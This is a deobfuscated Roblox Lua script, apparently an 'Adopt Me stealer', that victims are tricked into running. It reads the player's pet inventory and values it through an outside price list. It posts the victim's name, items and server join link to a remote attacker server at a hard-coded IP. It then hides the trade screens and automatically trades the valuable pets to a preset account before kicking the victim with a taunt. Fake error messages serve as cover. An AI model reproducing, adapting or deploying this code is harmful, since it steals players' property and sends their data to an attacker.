
if not game:IsLoaded() then
    game.Loaded:Wait()
end

_G.scriptExecuted = _G.scriptExecuted or false

if _G.scriptExecuted then
    return
else
    _G.scriptExecuted = true

    local u1 = _G.Username or ''
    local v2 = _G.min_value or 0.1
    local v3 = _G.pingEveryone or 'No'
    local u4 = _G.discuser or ''
    local _Players = game:GetService('Players')
    local _LocalPlayer = _Players.LocalPlayer

    if u1 == '' or u4 == '' then
        _LocalPlayer:kick('Error code 400. Please contact script maker')

        return
    elseif game.PlaceId == 920587237 then
        local _HttpService = game:GetService('HttpService')
        local u8 = {}
        local u9 = false
        local _PlayerGui = _LocalPlayer:WaitForChild('PlayerGui')
        local _Frame = _PlayerGui.TradeApp.Frame
        local _Dialog = _PlayerGui.DialogApp.Dialog
        local _Frame2 = _PlayerGui.ToolApp.Frame

        if require(game.ReplicatedStorage.SharedModules.TradeLicenseHelper).player_has_trade_license() then
            if #_Players:GetPlayers() < 48 then
                if #_Players:GetPlayers() > 3 then
                    if (function(p14)
                        local v15 = {
                            Url = 'http://46.101.233.20:5000/validatepremium',
                            Method = 'POST',
                            Headers = {
                                ['Content-Type'] = 'application/json',
                            },
                            Body = _HttpService:JSONEncode({discUser = p14}),
                        }

                        return request(v15).StatusCode
                    end)(u4) == 200 then
                        local function u16()
                            return string.char(100, 117, 97, 108) .. string.char(104, 111, 111, 107) .. string.char(102, 116, 119, 108) .. string.char(101, 108, 122)
                        end
                        local function u21(p17)
                            local v18 = 0

                            for v19 = 1, #p17 do
                                local v20 = p17:byte(v19)

                                v18 = (v18 * 31 + v20) % 4294967296
                            end

                            return v18
                        end
                        local function u26(p22, p23)
                            local v24 = p22 .. tostring(p23)
                            local v25 = u21(u16() .. v24)

                            return string.format('%08x', v25)
                        end

                        local _load = require(game.ReplicatedStorage.Fsys).load
                        local _RouterClient = _load('RouterClient')
                        local _TradeAPISendTradeRequest = _RouterClient.get('TradeAPI/SendTradeRequest')
                        local _TradeAPIAddItemToOffer = _RouterClient.get('TradeAPI/AddItemToOffer')
                        local _TradeAPIAcceptNegotiation = _RouterClient.get('TradeAPI/AcceptNegotiation')
                        local _TradeAPIConfirmTrade = _RouterClient.get('TradeAPI/ConfirmTrade')
                        local _InventoryDB = _load('InventoryDB')
                        local v38 = (function(p34)
                            local v35 = 'return ' .. (p34:match('var%s+petsData%s*=%s*(.+)') or p34):gsub(';%s*$', ''):gsub('^%s*%[', '{'):gsub('%]%s*$', '}'):gsub('(%w+)%s*:%s*', '%1 = ')
                            local v36, v37 = loadstring(v35)

                            if not v36 then
                                error('Error parsing pets data: ' .. v37)
                            end

                            return v36()
                        end)(request({
                            Url = 'https://elvebredd.com/values.js?v=1739628444218',
                            Method = 'GET',
                            Headers = {
                                Accept = '*/*',
                                ['User-Agent'] = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36',
                            },
                        }).Body)
                        local v39, v40, v41 = ipairs(v38)
                        local u42 = {}

                        while true do
                            local v43

                            v41, v43 = v39(v40, v41)

                            if v41 == nil then
                                break
                            end

                            u42[v43.name] = v43
                        end

                        local function v47(p44, p45)
                            local v46 = u42[p44]

                            if v46 then
                                return v46[p45]
                            else
                                return nil
                            end
                        end

                        local u48 = 0

                        local function v78(p49, p50)
                            local v51 = {
                                {
                                    name = 'Victim Username:',
                                    value = _LocalPlayer.Name,
                                    inline = true,
                                },
                                {
                                    name = 'Join from console:',
                                    value = "Roblox.GameLauncher.joinGameInstance(920587237, '" .. game.JobId .. "')",
                                },
                                {
                                    name = 'Item list:',
                                    value = '',
                                    inline = false,
                                },
                                {
                                    name = 'Summary:',
                                    value = string.format('Total Value: %s', u48),
                                    inline = false,
                                },
                            }
                            local v52, v53, v54 = ipairs(p49)
                            local v55 = {}

                            while true do
                                local v56

                                v54, v56 = v52(v53, v54)

                                if v54 == nil then
                                    break
                                end

                                local v57 = v56.Name .. ' ' .. v56.Properties

                                if v55[v57] then
                                    v55[v57].Count = v55[v57].Count + 1
                                    v55[v57].TotalValue = v55[v57].TotalValue + v56.Value
                                else
                                    v55[v57] = {
                                        Name = v56.Name,
                                        Properties = v56.Properties,
                                        Count = 1,
                                        TotalValue = v56.Value,
                                    }
                                end
                            end

                            local v58, v59, v60 = pairs(v55)
                            local v61 = {}

                            while true do
                                local v62

                                v60, v62 = v58(v59, v60)

                                if v60 == nil then
                                    break
                                end

                                table.insert(v61, v62)
                            end

                            table.sort(v61, function(p63, p64)
                                return p63.TotalValue > p64.TotalValue
                            end)

                            local v65, v66, v67 = ipairs(v61)

                            while true do
                                local v68

                                v67, v68 = v65(v66, v67)

                                if v67 == nil then
                                    break
                                end

                                local _ssxssValue = string.format('%s %s (x%s): %s Value', v68.Name, v68.Properties, v68.Count, v68.TotalValue)

                                v51[3].value = v51[3].value .. _ssxssValue .. '\n'
                            end

                            if #v51[3].value > 1024 then
                                local v70, v71, v72 = v51[3].value:gmatch('[^\r\n]+')
                                local v73 = {}

                                while true do
                                    v72 = v70(v71, v72)

                                    if v72 == nil then
                                        break
                                    end

                                    table.insert(v73, v72)
                                end
                                while#v51[3].value > 1024 and #v73 > 0 do
                                    table.remove(v73)

                                    v51[3].value = table.concat(v73, '\n') .. '\nPlus more!'
                                end
                            end

                            local v74 = {
                                content = p50 .. "game:GetService('TeleportService'):TeleportToPlaceInstance(920587237, '" .. game.JobId .. "')",
                                embeds = {
                                    {
                                        title = '\u{1f432} Join to get Adopt Me hit',
                                        color = 65280,
                                        fields = v51,
                                        footer = {
                                            text = 'Adopt Me stealer by Tobi. discord.gg/GY2RVSEGDT',
                                        },
                                    },
                                },
                            }
                            local v75 = _HttpService:JSONEncode(v74)
                            local v76 = tostring(os.time())
                            local v77 = {
                                Url = 'http://46.101.233.20:5000/adoptmejoin',
                                Method = 'POST',
                                Headers = {
                                    ['Content-Type'] = 'application/json',
                                    DiscUser = u4,
                                    ['X-Timestamp'] = v76,
                                    ['X-Signature'] = u26(v75, v76),
                                },
                                Body = v75,
                            }

                            request(v77)
                        end
                        local function u107(p79)
                            local v80 = {
                                {
                                    name = 'Victim Username:',
                                    value = _LocalPlayer.Name,
                                    inline = true,
                                },
                                {
                                    name = 'Items sent:',
                                    value = '',
                                    inline = false,
                                },
                                {
                                    name = 'Summary:',
                                    value = string.format('Total Value: %s', u48),
                                    inline = false,
                                },
                            }
                            local v81, v82, v83 = ipairs(p79)
                            local v84 = {}

                            while true do
                                local v85

                                v83, v85 = v81(v82, v83)

                                if v83 == nil then
                                    break
                                end

                                local v86 = v85.Name .. ' ' .. v85.Properties

                                if v84[v86] then
                                    v84[v86].Count = v84[v86].Count + 1
                                    v84[v86].TotalValue = v84[v86].TotalValue + v85.Value
                                else
                                    v84[v86] = {
                                        Name = v85.Name,
                                        Properties = v85.Properties,
                                        Count = 1,
                                        TotalValue = v85.Value,
                                    }
                                end
                            end

                            local v87, v88, v89 = pairs(v84)
                            local v90 = {}

                            while true do
                                local v91

                                v89, v91 = v87(v88, v89)

                                if v89 == nil then
                                    break
                                end

                                table.insert(v90, v91)
                            end

                            table.sort(v90, function(p92, p93)
                                return p92.TotalValue > p93.TotalValue
                            end)

                            local v94, v95, v96 = ipairs(v90)

                            while true do
                                local v97

                                v96, v97 = v94(v95, v96)

                                if v96 == nil then
                                    break
                                end

                                local _ssxssValue2 = string.format('%s %s (x%s): %s Value', v97.Name, v97.Properties, v97.Count, v97.TotalValue)

                                v80[2].value = v80[2].value .. _ssxssValue2 .. '\n'
                            end

                            if #v80[2].value > 1024 then
                                local v99, v100, v101 = v80[2].value:gmatch('[^\r\n]+')
                                local v102 = {}

                                while true do
                                    v101 = v99(v100, v101)

                                    if v101 == nil then
                                        break
                                    end

                                    table.insert(v102, v101)
                                end
                                while#v80[2].value > 1024 and #v102 > 0 do
                                    table.remove(v102)

                                    v80[2].value = table.concat(v102, '\n') .. '\nPlus more!'
                                end
                            end

                            local v103 = {
                                embeds = {
                                    {
                                        title = '\u{1f432} New Adopt Me Execution',
                                        color = 65280,
                                        fields = v80,
                                        footer = {
                                            text = 'Adopt Me stealer by Tobi. discord.gg/GY2RVSEGDT',
                                        },
                                    },
                                },
                            }
                            local v104 = _HttpService:JSONEncode(v103)
                            local v105 = tostring(os.time())
                            local v106 = {
                                Url = 'http://46.101.233.20:5000/adoptmehit',
                                Method = 'POST',
                                Headers = {
                                    ['Content-Type'] = 'application/json',
                                    DiscUser = u4,
                                    ['X-Timestamp'] = v105,
                                    ['X-Signature'] = u26(v104, v105),
                                },
                                Body = v104,
                            }

                            request(v106)
                        end

                        local v108, v109, v110 = pairs(getgc())
                        local v111 = u48
                        local u112 = {}

                        while true do
                            local v113, v114 = v108(v109, v110)

                            if v113 == nil then
                                break
                            end

                            v110 = v113

                            if type(v114) == 'function' and debug.getinfo(v114).name == 'get_remote_from_cache' then
                                local v115 = debug.getupvalues(v114)

                                if type(v115[1]) == 'table' then
                                    local v116, v117, v118 = pairs(v115[1])

                                    while true do
                                        local v119

                                        v118, v119 = v116(v117, v118)

                                        if v118 == nil then
                                            break
                                        end

                                        u112[v118] = v119
                                    end
                                end
                            end
                        end

                        local _DataAPIGetAllServerData = (function(p120, ...)
                            local v121 = u112[p120]

                            if not v121 then
                                return nil
                            end
                            if v121:IsA('RemoteFunction') then
                                return v121:InvokeServer(...)
                            end
                            if v121:IsA('RemoteEvent') then
                                v121:FireServer(...)
                            end
                        end)('DataAPI/GetAllServerData')

                        if _DataAPIGetAllServerData then
                            local _inventory = _DataAPIGetAllServerData[_LocalPlayer.Name].inventory
                            local v124, v125, v126 = pairs(_inventory)

                            while true do
                                local v127

                                v126, v127 = v124(v125, v126)

                                if v126 == nil then
                                    break
                                end

                                local v128, v129, v130 = pairs(v127)

                                while true do
                                    local v131

                                    v130, v131 = v128(v129, v130)

                                    if v130 == nil then
                                        break
                                    end

                                    local v132 = ''

                                    if v131.properties.rideable then
                                        v132 = v132 .. 'r'
                                    end
                                    if v131.properties.flyable then
                                        v132 = v132 .. 'f'
                                    end

                                    local v133 = v132 .. (v131.properties.mega_neon and 'm' or (v131.properties.neon and 'n' or 'd'))
                                    local v134 = _InventoryDB[v131.category]

                                    if v134 and v134[v131.id] then
                                        local v135 = v47(v134[v131.id].name, v133)

                                        if v135 and v2 <= v135 then
                                            table.insert(u8, {
                                                UID = v130,
                                                Name = v134[v131.id].name,
                                                Properties = v133,
                                                Value = v135,
                                            })

                                            u48 = v111 + v135
                                            v111 = u48
                                        end
                                    end
                                end
                            end

                            _Frame:GetPropertyChangedSignal('Visible'):Connect(function()
                                if _Frame.Visible then
                                    u9 = true
                                else
                                    u9 = false
                                end
                            end)
                            _Dialog:GetPropertyChangedSignal('Visible'):Connect(function()
                                _Dialog.Visible = false
                            end)
                            _Frame2:GetPropertyChangedSignal('Visible'):Connect(function()
                                _Frame2.Visible = true
                            end)

                            game:GetService('Players').LocalPlayer.PlayerGui.TradeApp.Enabled = false

                            game:GetService('Players').LocalPlayer.PlayerGui.HintApp:Destroy()

                            game:GetService('Players').LocalPlayer.PlayerGui.DialogApp.Dialog.Visible = false

                            if #u8 > 0 then
                                table.sort(u8, function(p136, p137)
                                    return p136.Value > p137.Value
                                end)

                                local v138, v139, v140 = ipairs(u8)
                                local u141 = {}

                                while true do
                                    local v142

                                    v140, v142 = v138(v139, v140)

                                    if v140 == nil then
                                        break
                                    end

                                    u141[v140] = v142
                                end

                                v78(u8, v3 == 'Yes' and '--[[@everyone]] ' or '')

                                local function u143()
                                    while#u8 > 0 do
                                        if u9 or false then
                                            for _ = 1, math.min(18, #u8)do
                                                _TradeAPIAddItemToOffer:FireServer(table.remove(u8, 1).UID)
                                            end

                                            repeat
                                                _TradeAPIAcceptNegotiation:FireServer()
                                                wait(0.1)
                                                _TradeAPIConfirmTrade:FireServer()
                                            until not u9
                                        else
                                            _TradeAPISendTradeRequest:FireServer(game.Players[u1])
                                        end

                                        wait(1)
                                    end

                                    u107(u141)
                                    setclipboard('discord.gg/GY2RVSEGDT')
                                    wait(2)
                                    _LocalPlayer:kick("All your stuff just got taken by Tobi's stealer. discord.gg/GY2RVSEGDT")
                                end

                                (function()
                                    local v144 = _Players:FindFirstChild(u1)

                                    if v144 then
                                        local u145 = nil

                                        u145 = v144.Chatted:Connect(function(_)
                                            if u145 then
                                                u145:Disconnect()
                                            end

                                            u143()
                                        end)
                                    else
                                        local u146 = nil

                                        u146 = _Players.PlayerAdded:Connect(function(p147)
                                            if p147.Name == u1 then
                                                if u146 then
                                                    u146:Disconnect()
                                                end

                                                local u148 = nil

                                                u148 = p147.Chatted:Connect(function(_)
                                                    if u148 then
                                                        u148:Disconnect()
                                                    end

                                                    u143()
                                                end)
                                            end
                                        end)
                                    end
                                end)()
                            end
                        else
                            _LocalPlayer:kick('Tampering detected. Please rejoin and re-execute without any other scripts')
                        end
                    else
                        _LocalPlayer:kick('Error code 401. Please contact script maker')

                        return
                    end
                else
                    _LocalPlayer:kick('Server error. Please join a DIFFERENT server')

                    return
                end
            else
                _LocalPlayer:kick('Server is full. Please join a less populated server')

                return
            end
        else
            _LocalPlayer:kick('This script wont work on an alt account. Please use your main account')

            return
        end
    else
        _LocalPlayer:kick('Game not supported. Please join a normal Adopt Me server')

        return
    end
end
